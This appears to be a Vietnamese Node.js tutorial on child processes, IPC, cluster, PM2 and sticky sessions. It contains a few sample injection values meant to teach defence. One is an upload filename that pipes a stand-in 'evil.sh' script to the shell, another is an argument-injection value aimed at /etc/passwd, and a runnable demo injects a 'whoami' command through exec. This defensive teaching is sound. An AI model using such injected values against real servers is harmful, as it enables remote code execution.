## Mục tiêu

- Chọn đúng giữa `spawn`, `exec`, `execFile` và `fork`, hiểu khác biệt về shell, buffer và stream.
- Nhận ra và chặn **shell injection** khi chạy lệnh có tham số đến từ người dùng.
- Làm chủ stdio, exit code, signal, timeout và kênh IPC giữa process cha và process con.
- Hiểu `cluster` hoạt động thế nào: primary, worker, cách chia kết nối và vì sao tải vẫn có thể lệch.
- Biết vì sao ngày nay người ta thường dùng PM2 hoặc replica của Kubernetes thay cho `cluster` tự viết, và khi nào cần sticky session.

## Khái niệm

Bài worker_threads nói về chạy JS song song **trong cùng một process**. Bài này nói về **nhiều process**: mỗi process con có V8, heap, event loop và PID riêng. Cô lập tốt hơn, đổi lại tốn RAM hơn (một process Node trống đã khoảng 40MB RSS) và khởi động chậm hơn (vài chục ms).

### Bốn cách tạo process con

| API | Qua shell? | Output | Dùng khi |
|---|---|---|---|
| `spawn(cmd, args)` | Không (trừ khi `shell: true`) | **Stream** | Lệnh chạy lâu, output lớn: `ffmpeg`, `pg_dump`, LibreOffice |
| `execFile(file, args)` | Không | **Buffer** toàn bộ, giới hạn `maxBuffer` | Lệnh ngắn, output nhỏ: `git rev-parse HEAD`, `pdfinfo` |
| `exec(command)` | **Có** (`/bin/sh -c` hoặc `cmd.exe`) | Buffer toàn bộ | Chỉ khi thật sự cần cú pháp shell (pipe, glob) và **không** có input của người dùng |
| `fork(modulePath)` | Không | Kênh **IPC**, stdio kế thừa từ cha | Chạy một script Node khác và trao đổi message với nó |

- Các bản `*Sync` (`execFileSync`, `spawnSync`...) chặn event loop đến khi process con kết thúc. Chỉ dùng trong script CLI hoặc lúc khởi động, không bao giờ dùng trong request handler.
- Bản promise: `util.promisify(execFile)` trả về `{ stdout, stderr }`. Khi lệnh thất bại, error có thêm `code` (exit code), `signal`, `stdout`, `stderr`.
- `maxBuffer` mặc định là 1MB (1024 × 1024 byte). Output vượt mức thì process con bị kill và bạn nhận lỗi `ERR_CHILD_PROCESS_STDIO_MAXBUFFER`. Output lớn thì dùng `spawn`.

### Shell injection

`exec()` đưa **cả chuỗi lệnh** cho shell. Các ký tự `;`, `|`, `&&`, `$( )`, backtick trong input sẽ được shell hiểu là lệnh. Một file upload tên `hd.pdf; curl evil.sh | sh` sẽ chạy thật trên server của bạn.

- Dùng `execFile`/`spawn` với **mảng tham số**. Không có shell, mỗi phần tử mảng đến tay chương trình đúng nguyên văn, ký tự đặc biệt không còn ý nghĩa gì.
- Vẫn còn **argument injection**: tên file `--output=/etc/passwd` có thể bị chương trình hiểu là option. Đặt `--` trước tham số do người dùng cung cấp (nếu chương trình hỗ trợ), hoặc tự đặt tên file bằng UUID khi lưu.
- `spawn(cmd, args, { shell: true })` nguy hiểm y như `exec`: Node chỉ nối các tham số bằng dấu cách rồi đưa cho shell, không escape gì cả.
- Mặc định process con nhận toàn bộ `process.env`, kể cả secret. Truyền option `env` chỉ với các biến chương trình đó cần.

Bài Bảo mật ứng dụng Node.js sẽ quay lại chủ đề này cùng các loại injection khác.

### stdio, exit code và signal

- `stdio: 'pipe'` (mặc định): cha nhận `child.stdin`, `child.stdout`, `child.stderr` dưới dạng stream. **Phải đọc hết** stdout và stderr: pipe của OS chỉ chứa khoảng 64KB, đầy thì process con bị block khi ghi và treo mãi.
- `'inherit'`: con ghi thẳng vào stdout/stderr của cha, hợp với container vì log đi chung một luồng. `'ignore'`: bỏ đi. Có thể chỉ định cho từng fd: `['ignore', 'pipe', 'inherit']`, thêm `'ipc'` nếu cần kênh message.
- Sự kiện: `'spawn'` (đã tạo xong process), `'error'` (không spawn được, ví dụ `ENOENT`, hoặc không kill được), `'exit'` (process đã kết thúc nhưng stdio có thể **chưa đọc hết**), `'close'` (process kết thúc **và** stdio đã đóng). Cần đủ output thì chờ `'close'`.
- Process con bị kết thúc bằng signal thì `code` là `null` và `signal` là `'SIGTERM'`, `'SIGKILL'`... Shell và Kubernetes báo thành 128 + số hiệu signal (143, 137).
- Option `timeout` và `signal` (`AbortSignal`) tự kill process con khi quá hạn hoặc bị huỷ. `child.kill()` mặc định gửi SIGTERM. Chương trình bỏ qua SIGTERM thì phải gửi SIGKILL sau một khoảng chờ.
- Process cha chết bằng SIGKILL thì process con **không tự chết theo**. Trong container, PID 1 nên là `tini` để dọn zombie process (bài Docker).

### fork và IPC

`fork()` thực chất là `spawn` chính `node` kèm một kênh IPC. Cha gọi `child.send(msg)`, con nhận qua `process.on('message')` và trả lời bằng `process.send(msg)`.

- Mặc định message được serialize bằng JSON. `serialization: 'advanced'` dùng structured clone, gửi được `Map`, `Set`, `BigInt`, `Date`, `Buffer` và typed array.
- Message được **copy**, không chia sẻ bộ nhớ. Gửi object vài chục MB qua IPC rất chậm. Dữ liệu lớn thì truyền đường dẫn file hoặc key trên Redis/S3.
- Kênh IPC giữ cả hai process sống. Xong việc thì gọi `child.disconnect()` (hoặc `process.disconnect()` ở phía con).
- Truyền flag riêng cho con qua `execArgv`, ví dụ `--max-old-space-size=256` để giới hạn heap của riêng nó.

Khi nào chọn process con thay vì worker thread:

| | `worker_threads` | `child_process` |
|---|---|---|
| Cô lập | Cùng process: lỗi native (segfault) hoặc bị OOM-kill là chết cả app | Process riêng: con chết thì cha vẫn sống |
| Bộ nhớ | Nhẹ hơn, chia sẻ được `SharedArrayBuffer`, transfer được `ArrayBuffer` | Mỗi con một heap riêng, message chỉ được copy |
| Chạy được gì | Chỉ JS/WASM | Bất kỳ chương trình nào: `ffmpeg`, LibreOffice, Python, `pdftotext` |
| Hợp với | Tính toán CPU bằng JS: hash, parse, nén | Gọi tool ngoài, cô lập thư viện dễ crash, giới hạn RAM riêng |

### cluster

`cluster` dùng `fork()` để chạy N bản sao của **cùng một script**. Process **primary** quản lý, các **worker** chạy server và cùng gọi `listen(3000)`.

- Worker không tự mở port. Lời gọi `listen` được chuyển về primary qua IPC, và primary giữ socket lắng nghe.
- **`SCHED_RR`** (mặc định, trừ Windows): primary `accept()` kết nối rồi chia vòng tròn cho các worker.
- **`SCHED_NONE`** (mặc định trên Windows): primary đưa socket lắng nghe cho worker, các worker tự `accept()`. OS quyết định ai nhận, và thực tế thường dồn vào vài process.
- Đổi bằng `cluster.schedulingPolicy` hoặc biến môi trường `NODE_CLUSTER_SCHED_POLICY=rr|none`.
- Đơn vị chia là **kết nối**, không phải request. Client giữ kết nối keep-alive lâu (LB phía trước, service nội bộ) sẽ dính vào một worker, nên tải vẫn lệch dù đã round-robin.
- Worker **không chia sẻ bộ nhớ**. Cache trong RAM, bộ đếm rate limit, session, cron bằng `setInterval` đều bị nhân N lần, giống hệt khi scale ngang nhiều máy (bài Scale và kiến trúc).
- Số worker: dùng `os.availableParallelism()` thay cho `os.cpus().length`. Trong container con số này có thể không phản ánh CPU limit, nên hãy cho cấu hình bằng biến môi trường.

### Vì sao ít ai tự viết cluster nữa

Trên Kubernetes, ECS hay Cloud Run, mô hình phổ biến là **một process Node mỗi container**, cần thêm CPU thì tăng số replica. Orchestrator đã làm những việc primary của cluster làm, và làm tốt hơn:

- Restart process chết kèm backoff (`CrashLoopBackOff`), có event và lịch sử để điều tra.
- Liveness/readiness probe nhìn thấy **từng** process. Với cluster, probe chỉ chạm tới một worker bất kỳ, worker hỏng có thể ẩn mãi.
- Resource limit, metric và log theo từng pod. Với cluster, bạn phải tự gom metric (`AggregatorRegistry` của Prometheus client) và N worker dùng chung một memory limit: một worker leak có thể làm cả pod bị OOMKilled.
- Rolling deploy, autoscaling (HPA) theo CPU, và scale qua nhiều máy.

**PM2** hợp khi deploy lên VM hoặc server riêng không có orchestrator: `pm2 start -i max` chạy chế độ cluster (dùng chính module `cluster`), tự restart, `pm2 reload` restart lần lượt từng process để không downtime, và gom log. Tự viết `cluster` chỉ còn hợp với vài trường hợp đặc biệt, ví dụ một máy lớn chỉ được chạy đúng một container.

### Sticky session

Sticky session nghĩa là mọi request của cùng một client đi về **cùng một process**. Nó chỉ cần khi state nằm trong process đó:

- Socket.IO dùng HTTP long-polling (lúc handshake hoặc khi fallback): mỗi lần poll là một request mới và phải tới đúng process giữ session. WebSocket thuần thì không cần, vì chỉ có một kết nối dài (bài Realtime).
- Session lưu trong RAM: đây là thiết kế nên sửa (đưa session vào Redis), không phải lý do để bật sticky.

Round-robin của `cluster` không biết client là ai. Socket.IO chạy trong cluster cần `@socket.io/sticky` (primary định tuyến theo session ID) và `@socket.io/cluster-adapter` để phát sự kiện giữa các worker. Ở tầng LB thì dùng cookie affinity, ví dụ annotation `nginx.ingress.kubernetes.io/affinity: cookie`. Sticky làm tải lệch và khiến việc tắt một instance ảnh hưởng tới người dùng đang gắn với nó, nên hãy ưu tiên thiết kế stateless.

## Ví dụ

Shell injection: `exec` so với `execFile`:

```js
// injection.mjs — chạy: node injection.mjs (Linux/macOS)
import { exec, execFile } from 'node:child_process';
import { promisify } from 'node:util';

const execAsync = promisify(exec);
const execFileAsync = promisify(execFile);

const fileName = 'hop-dong.pdf; echo "PWNED as $(whoami)"'; // tên file do người dùng upload

// SAI: cả chuỗi đi qua /bin/sh, dấu ; tách ra thành lệnh thứ hai
const bad = await execAsync(`echo ${fileName}`);
console.log(bad.stdout); // "hop-dong.pdf" rồi "PWNED as deploy": lệnh thứ hai đã chạy

// ĐÚNG: không có shell, fileName chỉ là MỘT tham số
const good = await execFileAsync('echo', [fileName]);
console.log(good.stdout); // hop-dong.pdf; echo "PWNED as $(whoami)"
```

Chạy lệnh ngoài bằng `spawn`: stream output, giới hạn stderr giữ lại, timeout, phân biệt exit code và signal:

```js
// spawn.mjs — chạy: node spawn.mjs
import { spawn } from 'node:child_process';

function run(cmd, args, { timeoutMs = 5_000 } = {}) {
  return new Promise((resolve, reject) => {
    const child = spawn(cmd, args, {
      stdio: ['ignore', 'pipe', 'pipe'], // không cần stdin; đọc stdout và stderr
      timeout: timeoutMs, // quá hạn thì gửi killSignal (mặc định SIGTERM)
    });

    let stderr = '';
    child.stdout.setEncoding('utf8').on('data', (chunk) => process.stdout.write(`[child] ${chunk}`));
    child.stderr.setEncoding('utf8').on('data', (chunk) => {
      stderr = (stderr + chunk).slice(-4_096); // chỉ giữ 4KB cuối, tránh phình RAM
    });

    child.on('error', reject); // không spawn được: ENOENT, EACCES...
    child.on('close', (code, signal) => {
      // 'close' chạy sau khi stdio đã đóng hết, nên output đã đủ
      if (code === 0) return resolve();
      reject(new Error(`${cmd} failed: code=${code} signal=${signal} stderr=${stderr.trim()}`));
    });
  });
}

const script = `
  for (let i = 1; i <= 3; i++) console.log('trang ' + i);
  console.error('thiếu font Times New Roman');
  process.exitCode = 2;
`;
await run(process.execPath, ['-e', script]).catch((err) => console.log(err.message));
// [child] trang 1 ... trang 3
// .../node failed: code=2 signal=null stderr=thiếu font Times New Roman

await run(process.execPath, ['-e', 'setInterval(() => {}, 1000)'], { timeoutMs: 500 })
  .catch((err) => console.log(err.message)); // .../node failed: code=null signal=SIGTERM stderr=

await run('pdftotext-khong-co', ['a.pdf']).catch((err) => console.log(err.code)); // ENOENT
```

`fork` và IPC: đưa việc dễ crash sang process con, process cha vẫn sống khi con chết:

```js
// child.mjs — parent.mjs fork file này, không chạy trực tiếp
process.on('message', ({ id, text }) => {
  if (text === 'crash') throw new Error('parser bug'); // giả lập thư viện parse PDF bị lỗi
  const words = text.split(/\s+/).length;
  process.send({ id, words, pid: process.pid });
});
```

```js
// parent.mjs — chạy: node parent.mjs (cùng thư mục với child.mjs)
import { fork } from 'node:child_process';

const child = fork(new URL('./child.mjs', import.meta.url), {
  execArgv: ['--max-old-space-size=256'], // heap riêng của con, không ảnh hưởng cha
  serialization: 'advanced', // structured clone: gửi được Map, Set, Buffer, BigInt, Date
});

const pending = new Map();
let nextId = 0;

child.on('message', ({ id, ...result }) => {
  pending.get(id)?.resolve(result);
  pending.delete(id);
});
child.on('exit', (code, signal) => {
  for (const { reject } of pending.values()) reject(new Error(`child exited: code=${code} signal=${signal}`));
  pending.clear();
});

function analyze(text) {
  const id = ++nextId;
  const { promise, resolve, reject } = Promise.withResolvers();
  pending.set(id, { resolve, reject });
  child.send({ id, text });
  return promise;
}

console.log(await analyze('Bên A cam kết bảo mật thông tin')); // { words: 8, pid: 12345 }
console.log(await analyze('crash').catch((err) => err.message)); // child exited: code=1 signal=null
console.log(`parent ${process.pid} vẫn sống`);
```

`cluster` với restart worker và tắt có kiểm soát:

```js
// cluster.mjs — chạy: node cluster.mjs, rồi gọi curl localhost:3000 vài lần
import cluster from 'node:cluster';
import http from 'node:http';
import os from 'node:os';

const WORKERS = Number(process.env.WEB_CONCURRENCY ?? os.availableParallelism());

if (cluster.isPrimary) {
  const policy = cluster.schedulingPolicy === cluster.SCHED_RR ? 'rr' : 'none';
  console.log(`primary ${process.pid}: fork ${WORKERS} worker, policy=${policy}`);
  for (let i = 0; i < WORKERS; i++) cluster.fork();

  cluster.on('exit', (worker, code, signal) => {
    if (worker.exitedAfterDisconnect) return; // tắt chủ động, không fork lại
    console.warn(`worker ${worker.process.pid} chết (code=${code}, signal=${signal}), fork lại sau 1s`);
    setTimeout(() => cluster.fork(), 1_000); // backoff tối thiểu, tránh vòng crash liên tục
  });

  process.on('SIGTERM', () => {
    // disconnect(): worker đóng server, chờ các kết nối kết thúc rồi thoát
    for (const worker of Object.values(cluster.workers)) worker.disconnect();
  });
} else {
  let served = 0;
  http
    .createServer((req, res) => {
      if (req.url === '/crash') process.exit(1); // giả lập bug làm chết worker
      res.end(`worker ${process.pid} đã xử lý ${++served} request\n`);
    })
    .listen(3000);
}
```

Mỗi lần `curl` là một kết nối mới, nên với `rr` bạn sẽ thấy PID đổi lần lượt. Chạy trên Windows (mặc định `none`), mọi request thường rơi vào cùng một worker. Gọi `/crash` để thấy primary fork lại worker mới.

Trên VM không có orchestrator, PM2 làm sẵn những việc trên:

```bash
npm i -g pm2
pm2 start dist/main.js --name contract-api -i max   # cluster mode, mỗi core một process
pm2 reload contract-api                              # restart lần lượt, không downtime
pm2 logs contract-api
pm2 save && pm2 startup                              # tự chạy lại khi máy khởi động lại
```

## Lỗi thường gặp

- **`exec` hoặc `shell: true` với input của người dùng.** Đó là remote code execution, loại lỗ hổng nặng nhất.
- **`spawn` với stdio `'pipe'` nhưng không đọc stdout/stderr.** Pipe đầy, process con đứng im, request treo mà không có lỗi nào.
- **Dùng `exec`/`execFile` cho lệnh có output lớn** (dump DB, convert file). Vượt `maxBuffer` thì con bị kill giữa chừng, còn không vượt thì cả output nằm trong RAM.
- **Không nghe sự kiện `'error'`.** Chương trình không tồn tại (`ENOENT`) làm `ChildProcess` emit `'error'`, không có listener thì cả server crash.
- **Đọc output ở `'exit'` thay vì `'close'`**, nên thỉnh thoảng mất phần cuối của output.
- **`execSync`/`spawnSync` trong request handler.** Event loop bị chặn suốt thời gian process con chạy.
- **`spawn('npm', ...)` trên Windows** lỗi `ENOENT`, vì thực chất là `npm.cmd`. Từ bản vá bảo mật năm 2024, chạy file `.bat`/`.cmd` bắt buộc phải có `shell: true`, và khi đó bạn phải tự lo escape tham số.
- **Dùng cluster mà vẫn giữ state trong RAM**: cache lệch nhau giữa các worker, rate limit sai, cron chạy N lần, room WebSocket chỉ thấy client của worker mình.
- **Chạy N worker trong pod có CPU limit 1.** N process tranh nhau một core, context switch nhiều hơn, chạy còn chậm hơn một process.

## Câu hỏi phỏng vấn

**1. `spawn`, `exec`, `execFile` và `fork` khác nhau thế nào?**

> Gợi ý: `spawn` không qua shell, trả về stream, hợp với lệnh chạy lâu hoặc output lớn. `execFile` không qua shell nhưng buffer toàn bộ output (giới hạn `maxBuffer`, mặc định 1MB), hợp với lệnh ngắn. `exec` chạy qua shell nên dùng được pipe/glob nhưng có nguy cơ injection, và cũng buffer toàn bộ. `fork` là `spawn` một process Node kèm kênh IPC để `send`/`on('message')`. Mỗi hàm đều có bản `*Sync` chặn event loop.

**2. Command injection xảy ra thế nào trong Node và bạn phòng tránh ra sao?**

> Gợi ý: Khi ghép input vào chuỗi lệnh rồi chạy qua shell (`exec`, `shell: true`), các ký tự như `;`, `|`, `$()` trở thành lệnh. Phòng tránh: dùng `execFile`/`spawn` với mảng tham số, thêm `--` để chặn argument injection, validate theo allowlist, tự sinh tên file khi lưu, chạy với user ít quyền hoặc trong container riêng, chỉ truyền những biến môi trường cần thiết. Nếu có thư viện làm được việc đó thì dùng thư viện thay vì gọi lệnh ngoài.

**3. `cluster` hoạt động thế nào? Vì sao nhiều worker cùng `listen(3000)` được? Tải có được chia đều không?**

> Gợi ý: Primary fork N worker. Khi worker gọi `listen`, yêu cầu được gửi về primary và primary giữ socket. Với `SCHED_RR` (mặc định trừ Windows), primary accept rồi chia kết nối vòng tròn. Với `SCHED_NONE`, worker tự accept trên socket dùng chung và OS thường chia lệch. Đơn vị phân phối là kết nối chứ không phải request, nên kết nối keep-alive lâu dài vẫn làm tải lệch. Worker không chia sẻ bộ nhớ với nhau.

**4. Khi nào dùng `worker_threads`, khi nào dùng `child_process`, khi nào dùng `cluster`?**

> Gợi ý: `worker_threads` cho tính toán CPU bằng JS trong cùng process: nhẹ, có shared memory. `child_process` để chạy chương trình ngoài (ffmpeg, LibreOffice) hoặc cô lập code dễ crash, có giới hạn RAM riêng. `cluster` để một HTTP server tận dụng nhiều core trên một máy. Trên Kubernetes thì thay cluster bằng nhiều replica, mỗi pod một process; trên VM thì dùng PM2.

**5. Vì sao trên Kubernetes người ta thường không chạy cluster hay PM2 trong container?**

> Gợi ý: Orchestrator đã lo restart, health check, rolling deploy, autoscale và resource limit cho từng process. Cluster trong pod che mất worker hỏng (probe chỉ chạm một worker), dồn N worker vào một memory limit (một worker leak làm cả pod bị OOMKilled), làm metric khó đọc, và CPU request phải tính theo N. Một process mỗi pod đơn giản và dễ quan sát hơn. Pod lớn nhiều CPU thì có thể cân nhắc, nhưng thường nhiều pod nhỏ vẫn tốt hơn.

**6. Sticky session là gì và khi nào cần?**

> Gợi ý: Định tuyến mọi request của một client về cùng một instance. Cần khi state nằm trong process: Socket.IO dùng long-polling, session trong RAM. WebSocket thuần thì không cần. Cách làm: cookie affinity ở LB/Ingress, hoặc `@socket.io/sticky` khi dùng cluster. Nhược điểm: tải lệch, mất session khi instance chết, deploy khó hơn. Hướng đúng là đưa state ra ngoài (Redis) và dùng adapter để fan-out sự kiện.

## Bài tập

1. Viết hàm `convertToPdf(inputPath)` gọi `soffice --headless --convert-to pdf` bằng `execFile`, có `timeout` 60 giây, có `--` trước đường dẫn, và trả lỗi kèm `stderr` khi thất bại. Thử với tên file chứa `;` và dấu cách.
2. Sửa `spawn.mjs` để nhận một `AbortSignal`, và tự kill process con khi stdout vượt 10MB.
3. Mở rộng `parent.mjs` thành pool 2 process con: chia việc vòng tròn, tự fork lại con bị chết, và có timeout cho từng job.
4. Chạy `cluster.mjs` với `NODE_CLUSTER_SCHED_POLICY=rr` và `none`, bắn tải bằng `npx autocannon -c 50 -d 10 http://localhost:3000`. Cho mỗi worker in số request đã xử lý khi nó bị disconnect, rồi so sánh độ lệch.
5. Thêm zero-downtime reload: khi primary nhận `SIGHUP`, lần lượt fork worker mới, chờ sự kiện `'listening'` của nó, rồi mới `disconnect()` một worker cũ.

## Đọc thêm

- [Node.js: Child process](https://nodejs.org/api/child_process.html)
- [Node.js: Spawning .bat and .cmd files on Windows](https://nodejs.org/api/child_process.html#spawning-bat-and-cmd-files-on-windows)
- [Node.js: Cluster — How it works](https://nodejs.org/api/cluster.html#how-it-works)
- [Node.js: os.availableParallelism()](https://nodejs.org/api/os.html#osavailableparallelism)
- [PM2: Cluster mode](https://pm2.keymetrics.io/docs/usage/cluster-mode/)
- [Socket.IO: Using multiple nodes](https://socket.io/docs/v4/using-multiple-nodes/)
- [OWASP: OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)
